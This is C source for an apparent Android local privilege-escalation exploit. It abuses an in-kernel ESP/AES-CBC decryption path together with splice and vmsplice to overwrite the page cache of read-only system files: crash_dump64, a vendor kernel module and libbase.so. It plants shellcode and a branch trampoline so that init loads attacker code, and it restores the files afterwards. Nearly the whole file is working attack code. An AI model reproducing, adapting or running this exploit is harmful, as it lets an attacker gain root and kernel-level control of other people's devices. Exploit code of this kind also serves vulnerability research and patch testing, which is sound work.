#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <stdint.h>
#include <unistd.h>
#include <fcntl.h>
#include <errno.h>
#include <sched.h>
#include <sys/socket.h>
#include <sys/uio.h>
#include <sys/types.h>
#include <sys/syscall.h>
#include <sys/wait.h>
#include <sys/stat.h>
#include <sys/utsname.h>
#include <netinet/in.h>
#include <arpa/inet.h>
#include "aes256.h"

#define TARGET_LIB    "/system/lib64/libbase.so"
#define TARGET_SYMBOL "_ZN7android4base9ShouldLogENS0_11LogSeverityEPKc"
#define MUTEX_PATH    "/dev/df4"
#define LKM_TARGET    "/vendor/lib/modules/mtk_test_cdev.ko"
#define BOOT_READY_PATH "/dev/df_boot"
static const char kCrashDump[] = "/apex/com.android.runtime/bin/crash_dump64";

static int      g_encap_port;
static int      g_sender_port;
static uint32_t g_spi;
static uint8_t  g_aes_key[32];
static uint32_t g_seq = 1;

struct PatchRestore {
    const char *lib;
    uint64_t    tramp_aligned;
    uint8_t     tramp_orig[16];
    uint64_t    shell_off;
    uint32_t    shell_padded;
    char        shell_orig[2048];
    int         valid;
};

static struct PatchRestore g_restore;

extern char payload_data[];
extern char payload_start[];
extern char payload_first_inst_copy[];
extern uint32_t payload_len;
extern char lkm_blob_start[];
extern char lkm_blob_end[];
extern char splice_helper_start[];
extern char splice_helper_end[];

static char   *g_lkm_orig;
static size_t  g_lkm_size;
static int     g_lkm_valid;
static const char *g_helper_target;
static char   *g_crash_orig;
static size_t  g_crash_size;
static int     g_crash_valid;

/* IV = AES256_ECB_DEC(key, old_content) XOR desired
 * so that the kernel's CBC decrypt of the ESP payload writes "desired"
 * into the page-cache block. */
static void compute_iv(const uint8_t old_content[16], const uint8_t desired[16],
                       uint8_t iv[16])
{
    uint8_t dec[16];
    aes256_ecb_decrypt(g_aes_key, old_content, dec);
    for (int i = 0; i < 16; i++)
        iv[i] = dec[i] ^ desired[i];
}

static int do_one_write_cbc(int pipe_rd, int pipe_wr, int sk_send, int file_fd,
                            off_t offset, const uint8_t iv[16])
{
    uint8_t hdr[24];
    *(uint32_t *)(hdr + 0) = htonl(g_spi);
    *(uint32_t *)(hdr + 4) = htonl(g_seq++);
    memcpy(hdr + 8, iv, 16);

    struct iovec iov = { .iov_base = hdr, .iov_len = 24 };
    if (vmsplice(pipe_wr, &iov, 1, SPLICE_F_GIFT) != 24) {
        printf("vmsplice hdr failed: %s\n", strerror(errno));
        return -1;
    }

    off_t off = offset;
    if (splice(file_fd, &off, pipe_wr, NULL, 16, SPLICE_F_MOVE) != 16) {
        printf("splice file failed: %s\n", strerror(errno));
        return -1;
    }

    ssize_t s = splice(pipe_rd, NULL, sk_send, NULL, 40, 0);
    if (s != 40) {
        printf("splice pipe->udp: %zd expected 40\n", s);
        return -1;
    }
    return 0;
}

/* Patch len bytes (multiple of 16) of a directly readable system file's
 * page cache, starting at file offset foff. */
static int patch_file_cbc(const char *path, const char *payload, size_t len,
                          size_t foff)
{
    if (len % 16 != 0) {
        printf("patch_file_cbc: len=%zu not multiple of 16\n", len);
        return -1;
    }

    int sk_send = socket(AF_INET, SOCK_DGRAM, 0);
    if (sk_send < 0) {
        printf("socket failed: %s\n", strerror(errno));
        return -1;
    }
    int opt = 1;
    setsockopt(sk_send, SOL_SOCKET, SO_REUSEADDR, &opt, sizeof(opt));

    struct sockaddr_in src = {
        .sin_family = AF_INET,
        .sin_port   = htons((uint16_t)g_sender_port),
        .sin_addr   = { .s_addr = htonl(INADDR_LOOPBACK) },
    };
    if (bind(sk_send, (struct sockaddr *)&src, sizeof(src)) < 0) {
        printf("bind port %d failed: %s\n", g_sender_port, strerror(errno));
        close(sk_send);
        return -1;
    }

    struct sockaddr_in dst = {
        .sin_family = AF_INET,
        .sin_port   = htons((uint16_t)g_encap_port),
        .sin_addr   = { .s_addr = htonl(INADDR_LOOPBACK) },
    };
    if (connect(sk_send, (struct sockaddr *)&dst, sizeof(dst)) < 0) {
        printf("connect failed: %s\n", strerror(errno));
        close(sk_send);
        return -1;
    }

    int file_fd = open(path, O_RDONLY);
    if (file_fd < 0) {
        printf("open %s failed: %s\n", path, strerror(errno));
        close(sk_send);
        return -1;
    }

    int pfd[2];
    if (pipe(pfd) < 0) {
        printf("pipe failed: %s\n", strerror(errno));
        close(file_fd);
        close(sk_send);
        return -1;
    }

    int rc = 0;
    for (size_t i = 0; i < len / 16; i++) {
        off_t off = (off_t)(foff + i * 16);
        uint8_t old_content[16] = { 0 };
        if (pread(file_fd, old_content, 16, off) != 16) {
            printf("pread at 0x%lx failed: %s\n", (long)off, strerror(errno));
            rc = -1;
            break;
        }

        uint8_t desired[16] = { 0 };
        memcpy(desired, payload + i * 16, 16);

        uint8_t iv[16];
        compute_iv(old_content, desired, iv);

        if (do_one_write_cbc(pfd[0], pfd[1], sk_send, file_fd, off, iv) < 0) {
            printf("write #%zu at 0x%lx failed\n", i, (long)off);
            rc = -1;
            break;
        }
    }

    close(pfd[0]);
    close(pfd[1]);
    close(file_fd);
    close(sk_send);
    if (rc == 0)
        printf("patched %zu bytes to %s+0x%zx\n", len, path, foff);
    return rc;
}

static int verify_bytes(const char *path, size_t off, const void *expected,
                        size_t len)
{
    int fd = open(path, O_RDONLY);
    if (fd < 0) {
        printf("verify open %s failed: %s\n", path, strerror(errno));
        return -1;
    }
    uint8_t *tmp = malloc(len);
    if (!tmp) {
        close(fd);
        return -1;
    }
    ssize_t n = pread(fd, tmp, len, (off_t)off);
    close(fd);
    int ok = (n == (ssize_t)len && memcmp(tmp, expected, len) == 0);
    free(tmp);
    if (!ok) {
        printf("verify failed at %s+0x%zx (n=%zd len=%zu)\n",
               path, off, n, len);
        return -1;
    }
    return 0;
}

static int spawn_crash_dump(off_t offset, int write_fd, int target_fd,
                            const char *mode)
{
    char offstr[24];
    snprintf(offstr, sizeof(offstr), "%ld", (long)offset);
    int pid = (int)syscall(__NR_clone, SIGCHLD | CLONE_VFORK | CLONE_VM,
                           0, 0, 0, 0);
    if (pid < 0) {
        printf("crash_dump clone failed: %s\n", strerror(errno));
        return -1;
    }
    if (pid == 0) {
        if (write_fd != target_fd && dup2(write_fd, target_fd) < 0)
            _exit(1);
        if (mode)
            execl(kCrashDump, "crashdump64", offstr, g_helper_target, mode, NULL);
        else
            execl(kCrashDump, "crashdump64", offstr, g_helper_target, NULL);
        _exit(1);
    }
    int st = 0;
    TEMP_FAILURE_RETRY(waitpid(pid, &st, 0));
    return st;
}

static int read_vendor_content(off_t offset, uint8_t buf[16])
{
    int rdpipe[2];
    if (pipe(rdpipe) < 0) {
        printf("pipe failed: %s\n", strerror(errno));
        return -1;
    }
    int status = spawn_crash_dump(offset, rdpipe[1], 0, "r");
    close(rdpipe[1]);
    int n = 0;
    if (status >= 0 && WIFEXITED(status) && WEXITSTATUS(status) == 0)
        n = (int)TEMP_FAILURE_RETRY(read(rdpipe[0], buf, 16));
    close(rdpipe[0]);
    if (status < 0)
        return -1;
    if (n != 16) {
        if (WIFEXITED(status))
            printf("read vendor at 0x%lx failed: status=%d\n",
                   (long)offset, WEXITSTATUS(status));
        else
            printf("read vendor at 0x%lx failed: status=0x%x\n",
                   (long)offset, status);
        return -1;
    }
    return 0;
}

static int do_one_write_vendor(int pipe_rd, int pipe_wr, int sk_send,
                               off_t offset, const uint8_t iv[16])
{
    uint8_t hdr[24];
    *(uint32_t *)(hdr + 0) = htonl(g_spi);
    *(uint32_t *)(hdr + 4) = htonl(g_seq++);
    memcpy(hdr + 8, iv, 16);

    struct iovec iov = { .iov_base = hdr, .iov_len = 24 };
    if (vmsplice(pipe_wr, &iov, 1, SPLICE_F_GIFT) != 24) {
        printf("vmsplice hdr failed: %s\n", strerror(errno));
        return -1;
    }

    int st = spawn_crash_dump(offset, pipe_wr, 1, NULL);
    if (st < 0)
        return -1;
    if (!(WIFEXITED(st) && WEXITSTATUS(st) == 0)) {
        printf("splice helper failed at 0x%lx: status=0x%x\n",
               (long)offset, st);
        return -1;
    }

    ssize_t s = splice(pipe_rd, NULL, sk_send, NULL, 40, 0);
    if (s != 40) {
        printf("splice pipe->udp: %zd expected 40\n", s);
        return -1;
    }
    return 0;
}

static int patch_vendor_file(const char *path, const char *payload,
                             size_t len, size_t foff)
{
    if (len % 16 != 0) {
        printf("patch_vendor_file: len=%zu not multiple of 16\n", len);
        return -1;
    }
    g_helper_target = path;

    int sk_send = socket(AF_INET, SOCK_DGRAM, 0);
    if (sk_send < 0) {
        printf("socket failed: %s\n", strerror(errno));
        return -1;
    }
    int opt = 1;
    setsockopt(sk_send, SOL_SOCKET, SO_REUSEADDR, &opt, sizeof(opt));
    struct sockaddr_in src = {
        .sin_family = AF_INET,
        .sin_port   = htons((uint16_t)g_sender_port),
        .sin_addr   = { .s_addr = htonl(INADDR_LOOPBACK) },
    };
    if (bind(sk_send, (struct sockaddr *)&src, sizeof(src)) < 0) {
        printf("bind port %d failed: %s\n", g_sender_port, strerror(errno));
        close(sk_send);
        return -1;
    }
    struct sockaddr_in dst = {
        .sin_family = AF_INET,
        .sin_port   = htons((uint16_t)g_encap_port),
        .sin_addr   = { .s_addr = htonl(INADDR_LOOPBACK) },
    };
    if (connect(sk_send, (struct sockaddr *)&dst, sizeof(dst)) < 0) {
        printf("connect failed: %s\n", strerror(errno));
        close(sk_send);
        return -1;
    }

    int pfd[2];
    if (pipe(pfd) < 0) {
        printf("pipe failed: %s\n", strerror(errno));
        close(sk_send);
        return -1;
    }

    int rc = 0;
    for (size_t i = 0; i < len / 16; i++) {
        off_t off = (off_t)(foff + i * 16);
        uint8_t old_content[16] = { 0 };
        if (read_vendor_content(off, old_content) < 0) {
            rc = -1;
            break;
        }
        uint8_t desired[16] = { 0 };
        memcpy(desired, payload + i * 16, 16);
        uint8_t iv[16];
        compute_iv(old_content, desired, iv);
        if (do_one_write_vendor(pfd[0], pfd[1], sk_send, off, iv) < 0) {
            printf("vendor write #%zu at 0x%lx failed\n", i, (long)off);
            rc = -1;
            break;
        }
    }
    close(pfd[0]);
    close(pfd[1]);
    close(sk_send);
    if (rc == 0)
        printf("patched %zu bytes to %s+0x%zx (via crash_dump bridge)\n",
               len, path, foff);
    return rc;
}

static int patch_helper(void)
{
    size_t helper_len = (size_t)(splice_helper_end - splice_helper_start);
    size_t padded = (helper_len + 15) & ~(size_t)15;
    char *buf = calloc(1, padded);
    char *orig = malloc(padded);
    if (!buf || !orig) {
        printf("crash_dump helper allocation failed\n");
        free(buf);
        free(orig);
        return -1;
    }
    memcpy(buf, splice_helper_start, helper_len);

    int fd = open(kCrashDump, O_RDONLY);
    if (fd < 0 || pread(fd, orig, padded, 0) != (ssize_t)padded) {
        printf("save crash_dump64 failed: %s\n",
               fd < 0 ? strerror(errno) : "short read");
        if (fd >= 0) close(fd);
        free(buf);
        free(orig);
        return -1;
    }
    close(fd);
    g_crash_orig = orig;
    g_crash_size = padded;
    g_crash_valid = 1;
    if (patch_file_cbc(kCrashDump, buf, padded, 0) != 0 ||
        verify_bytes(kCrashDump, 0, buf, padded) != 0) {
        printf("crash_dump64 helper patch failed\n");
        free(buf);
        return -1;
    }
    printf("patched crash_dump64 with splicehelper (%zu bytes)\n", padded);
    free(buf);
    return 0;
}

static void restore_crash_dump(void)
{
    if (!g_crash_valid)
        return;
    int rc = patch_file_cbc(kCrashDump, g_crash_orig, g_crash_size, 0);
    int v = verify_bytes(kCrashDump, 0, g_crash_orig, g_crash_size);
    if (rc == 0 && v == 0)
        printf("crash_dump64 restore verified\n");
    else
        printf("crash_dump64 restore FAILED rc=%d v=%d\n", rc, v);
    free(g_crash_orig);
    g_crash_orig = NULL;
    g_crash_size = 0;
    g_crash_valid = 0;
}

static int patch_vendor_lkm(void)
{
    size_t blob_len = (size_t)(lkm_blob_end - lkm_blob_start);
    size_t padded = (blob_len + 15) & ~(size_t)15;
    g_helper_target = LKM_TARGET;
    char *buf = calloc(1, padded);
    g_lkm_orig = malloc(padded);
    if (!buf || !g_lkm_orig) {
        printf("LKM bridge allocation failed\n");
        free(buf);
        free(g_lkm_orig);
        g_lkm_orig = NULL;
        return -1;
    }
    memcpy(buf, lkm_blob_start, blob_len);

    // Read the original prefix through the crash_dump bridge so we can
    // restore the vendor-file page cache after the test.
    g_lkm_size = padded;
    for (size_t i = 0; i < padded; i += 16) {
        if (read_vendor_content((off_t)i, (uint8_t *)g_lkm_orig + i) < 0) {
            printf("read original vendor prefix failed at 0x%zx\n", i);
            free(buf);
            free(g_lkm_orig);
            g_lkm_orig = NULL;
            g_lkm_size = 0;
            return -1;
        }
    }
    g_lkm_valid = 1;
    printf("patching vendor-file module target via crash_dump: %s (%zu bytes, blob %zu)\n",
           LKM_TARGET, padded, blob_len);
    if (patch_vendor_file(LKM_TARGET, buf, padded, 0) != 0) {
        printf("vendor LKM page-cache patch failed\n");
        free(buf);
        return -1;
    }
    for (size_t i = 0; i < padded; i += 16) {
        uint8_t check[16];
        if (read_vendor_content((off_t)i, check) < 0 ||
            memcmp(check, buf + i, 16) != 0) {
            printf("vendor LKM verification failed at 0x%zx\n", i);
            free(buf);
            return -1;
        }
    }
    free(buf);
    printf("vendor LKM page-cache verification passed\n");
    return 0;
}

static void restore_vendor_lkm(void)
{
    if (!g_lkm_valid)
        return;
    printf("\n=== restore vendor target ===\n");
    int rc = patch_vendor_file(LKM_TARGET, g_lkm_orig, g_lkm_size, 0);
    int v = -1;
    if (rc == 0) {
        v = 0;
        for (size_t i = 0; i < g_lkm_size; i += 16) {
            uint8_t check[16];
            if (read_vendor_content((off_t)i, check) < 0 ||
                memcmp(check, g_lkm_orig + i, 16) != 0) {
                v = -1;
                break;
            }
        }
    }
    if (rc == 0 && v == 0)
        printf("vendor restore verified\n");
    else
        printf("vendor restore FAILED rc=%d v=%d\n", rc, v);
    free(g_lkm_orig);
    g_lkm_orig = NULL;
    g_lkm_size = 0;
    g_lkm_valid = 0;
}

int find_hook_target(const char *lib, const char *sym, uint64_t *hook,
                     uint64_t *payload, uint32_t *first_insn,
                     size_t shellcode_size);

static int patch_hook(const char *lib, const char *sym,
                      char *stage_data, uint32_t stage_len, char *stage_start,
                      char *first_inst_copy, struct PatchRestore *restore)
{
    const uint32_t BRANCH = 0x14000000;
    uint32_t start_delta = (uint32_t)(stage_start - stage_data);

    size_t padded;
    char *buf = calloc(1, (stage_len + 15) & ~(size_t)15);
    if (!buf) {
        printf("stage alloc failed\n");
        return -1;
    }
    padded = (stage_len + 15) & ~(size_t)15;
    memcpy(buf, stage_data, stage_len);

    if (padded > sizeof(restore->shell_orig)) {
        printf("shellcode too large to save (%zu > %zu)\n",
               padded, sizeof(restore->shell_orig));
        free(buf);
        return -1;
    }

    uint64_t hook_off, shell_off;
    uint32_t first_insn;
    printf("Finding symbol offsets for %s:\n", lib);
    if (find_hook_target(lib, sym, &hook_off, &shell_off, &first_insn, padded)) {
        printf("failed to find offsets for %s\n", lib);
        free(buf);
        return 1;
    }
    printf("Found: hook=0x%lx shellcode=0x%lx len=%u padded=%zu\n",
           hook_off, shell_off, stage_len, padded);

    uint32_t hook_insn = BRANCH |
        (((shell_off + start_delta - hook_off) >> 2) & 0x3ffffff);

    if (first_insn == hook_insn) {
        printf("%s already patched\n", lib);
        free(buf);
        return 0;
    }

    uint32_t jmpback = BRANCH |
        ((((hook_off + 4) - (shell_off + stage_len - 4)) >> 2) & 0x3ffffff);
    *(uint32_t *)&buf[stage_len - 4] = jmpback;
    *(uint32_t *)&buf[first_inst_copy - stage_data] = first_insn;

    uint64_t aligned = hook_off & ~(uint64_t)15;
    int fd = open(lib, O_RDONLY);
    if (fd < 0) {
        printf("open %s failed: %s\n", lib, strerror(errno));
        free(buf);
        return -1;
    }
    int ok = pread(fd, restore->shell_orig, padded, (off_t)shell_off) ==
                 (ssize_t)padded &&
             pread(fd, restore->tramp_orig, 16, (off_t)aligned) == 16;
    close(fd);
    if (!ok) {
        printf("pread %s save failed\n", lib);
        free(buf);
        return -1;
    }

    restore->lib           = lib;
    restore->shell_off     = shell_off;
    restore->shell_padded  = (uint32_t)padded;
    restore->tramp_aligned = aligned;
    restore->valid         = 1;

    printf("patch: %s <- shellcode (%zu bytes)\n", lib, padded);
    int ret = patch_file_cbc(lib, buf, padded, shell_off);
    if (ret) {
        printf("patch: %s shellcode patch failed: %d\n", lib, ret);
        free(buf);
        return ret;
    }
    if (verify_bytes(lib, shell_off, buf, padded) != 0) {
        printf("patch: %s shellcode verification failed\n", lib);
        free(buf);
        return -1;
    }

    int pos = (int)(hook_off & 15);
    uint8_t blk[16];
    memcpy(blk, restore->tramp_orig, 16);
    memcpy(&blk[pos], &hook_insn, 4);
    printf("patch: %s <- trampoline (16 bytes)\n", lib);
    int ret2 = patch_file_cbc(lib, (char *)blk, 16, (size_t)aligned);
    if (ret2) {
        printf("patch: %s trampoline patch failed: %d\n", lib, ret2);
        free(buf);
        return ret2;
    }
    if (verify_bytes(lib, aligned, blk, 16) != 0) {
        printf("patch: %s trampoline verification failed\n", lib);
        free(buf);
        return -1;
    }
    free(buf);
    return 0;
}

static int create_orphan_process(void)
{
    printf("Triggering hook...\n");
    int pid = fork();
    if (pid < 0) {
        printf("Failed to create orphan: %s\n", strerror(errno));
        return -1;
    }
    if (pid == 0) {
        int pid2 = fork();
        if (pid2 == 0) {
            sleep(1);
            _exit(0);
        }
        _exit(0);
    }
    TEMP_FAILURE_RETRY(waitpid(pid, NULL, 0));
    return 0;
}

static void cleanup(void)
{
    if (!g_restore.valid)
        return;
    printf("\n=== cleanup ===\n");
    printf("restoring trampoline in %s\n", g_restore.lib);
    int rc1 = patch_file_cbc(g_restore.lib, (char *)g_restore.tramp_orig, 16,
                             (size_t)g_restore.tramp_aligned);
    printf("restoring shellcode in %s\n", g_restore.lib);
    int rc2 = patch_file_cbc(g_restore.lib, g_restore.shell_orig,
                             g_restore.shell_padded,
                             (size_t)g_restore.shell_off);
    int v1 = verify_bytes(g_restore.lib, (size_t)g_restore.tramp_aligned,
                          g_restore.tramp_orig, 16);
    int v2 = verify_bytes(g_restore.lib, (size_t)g_restore.shell_off,
                          g_restore.shell_orig, g_restore.shell_padded);
    if (rc1 == 0 && rc2 == 0 && v1 == 0 && v2 == 0)
        printf("cleanup verified\n");
    else
        printf("cleanup FAILED rc1=%d rc2=%d v1=%d v2=%d\n",
               rc1, rc2, v1, v2);
    g_restore.valid = 0;
}

static int hex_to_bytes(const char *hex, uint8_t *out, size_t len)
{
    if (strlen(hex) != len * 2)
        return -1;
    for (size_t i = 0; i < len; i++) {
        unsigned int b;
        if (sscanf(hex + i * 2, "%2x", &b) != 1)
            return -1;
        out[i] = (uint8_t)b;
    }
    return 0;
}

static void usage(const char *argv0)
{
    fprintf(stderr,
            "usage: %s --encap-port N --sender-port N --spi N --aes-key HEX\n",
            argv0);
}

static int setup(int argc, char **argv)
{
    int encap_port = 0, sender_port = 0;
    uint32_t spi = 0;
    uint8_t aes_key[32];
    int have_aes = 0;

    for (int i = 1; i < argc; i++) {
        const char *a = argv[i];
        if (!strcmp(a, "--encap-port") && i + 1 < argc)
            encap_port = atoi(argv[++i]);
        else if (!strcmp(a, "--sender-port") && i + 1 < argc)
            sender_port = atoi(argv[++i]);
        else if (!strcmp(a, "--spi") && i + 1 < argc)
            spi = (uint32_t)strtoul(argv[++i], NULL, 0);
        else if (!strcmp(a, "--aes-key") && i + 1 < argc)
            have_aes = hex_to_bytes(argv[++i], aes_key, sizeof(aes_key)) == 0;
        else {
            usage(argv[0]);
            return 2;
        }
    }
    if (!encap_port || !sender_port || !spi || !have_aes) {
        usage(argv[0]);
        return 2;
    }

    g_encap_port  = encap_port;
    g_sender_port = sender_port;
    g_spi         = spi;
    g_seq         = 1;
    memcpy(g_aes_key, aes_key, 32);

    printf("=== setup ===\n");
    printf("target: %s %s\n", TARGET_LIB, TARGET_SYMBOL);
    printf("encap port: %d sender port: %d spi: 0x%x\n",
           encap_port, sender_port, spi);
    printf("payload len: %u\n", payload_len);
    return 0;
}

int main(int argc, char **argv)
{
    setvbuf(stdout, NULL, _IONBF, 0);
    if (setup(argc, argv) != 0)
        return 2;

    if (access(MUTEX_PATH, F_OK) == 0) {
        printf("%s already exists; a previous payload ran in this boot. "
               "Not patching again.\n", MUTEX_PATH);
        return 4;
    }

    printf("\n=== exploit ===\n");
    int rc = 3;
    rc = 2;
    if (patch_helper() != 0)
        goto done;
    if (patch_vendor_lkm() != 0)
        goto done;
    if (patch_hook(TARGET_LIB, TARGET_SYMBOL,
                   payload_data, payload_len, payload_start,
                   payload_first_inst_copy, &g_restore))
        goto done;
    usleep(500000);

    if (create_orphan_process() < 0)
        goto done;

    for (int elapsed = 0; elapsed < 10000; elapsed += 10) {
        usleep(10000);
        if (access(MUTEX_PATH, F_OK) == 0) {
            printf("%s present: init executed the payload\n", MUTEX_PATH);
            printf("init should have executed vendor_modprobe insmod\n");
            printf("waiting for module init before restoring libbase/vendor pages\n");
            int ready = 0;
            for (int w = 0; w < 15000; w += 50) {
                if (access(BOOT_READY_PATH, F_OK) == 0) {
                    ready = 1;
                    break;
                }
                usleep(50000);
            }
            printf("bootstrap marker (%s): %s\n",
                   BOOT_READY_PATH, ready ? "present" : "not seen");
            sleep(1);
            rc = 0;
            break;
        }
    }
    if (rc != 0)
        printf("timeout: init did not execute the hook\n");

done:
    cleanup();
    restore_vendor_lkm();
    restore_crash_dump();
    return rc;
}
